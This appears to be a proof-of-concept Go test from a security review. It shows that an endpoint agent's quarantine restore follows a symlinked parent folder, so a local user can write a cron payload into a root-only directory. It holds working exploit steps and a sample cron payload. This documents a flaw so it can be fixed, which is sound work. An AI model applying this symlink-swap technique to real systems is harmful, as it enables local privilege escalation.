// PoC (security review 2026-12-10, finding SR-03). NOT part of the build.
// Copy into internal/modules/respond/ of a TEMPORARY copy of the agent tree
// and run: go test -run TestPoCRestoreFollowsSwappedParent ./internal/modules/respond/
package respond

import (
	"os"
	"path/filepath"
	"testing"
)

// A local user owns the folder that held the quarantined file. After the
// quarantine (no race needed) the user replaces that folder with a symlink
// (a junction on Windows) to a directory only root/SYSTEM may write. RESTORE_FILE
// then writes the attacker's bytes into that directory as the agent.
func TestPoCRestoreFollowsSwappedParent(t *testing.T) {
	base := t.TempDir()
	state := filepath.Join(base, "state")
	userDir := filepath.Join(base, "home", "bob", "dl") // user-owned
	target := filepath.Join(base, "root-only")         // e.g. /var/spool/cron/crontabs, C:\Windows\System32
	for _, d := range []string{state, userDir, target} {
		if err := os.MkdirAll(d, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	evil := filepath.Join(userDir, "root") // file name chosen to match the target name
	if err := os.WriteFile(evil, []byte("* * * * * id > /tmp/pwned\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	q, err := newQuarantineStore(state, 0)
	if err != nil {
		t.Fatal(err)
	}
	item, err := q.Quarantine(evil, "", "cmd-1", nil)
	if err != nil {
		t.Fatal(err)
	}
	// User swaps the (now empty) parent folder for a link to the target.
	if err := os.Remove(userDir); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(target, userDir); err != nil {
		t.Fatal(err)
	}
	if _, err := q.Restore(item.ID); err != nil {
		t.Fatalf("restore refused (finding would be fixed): %v", err)
	}
	got, err := os.ReadFile(filepath.Join(target, "root"))
	if err != nil {
		t.Fatalf("file not redirected: %v", err)
	}
	t.Logf("CONFIRMED: restore wrote %d attacker bytes into %s", len(got), target)
}
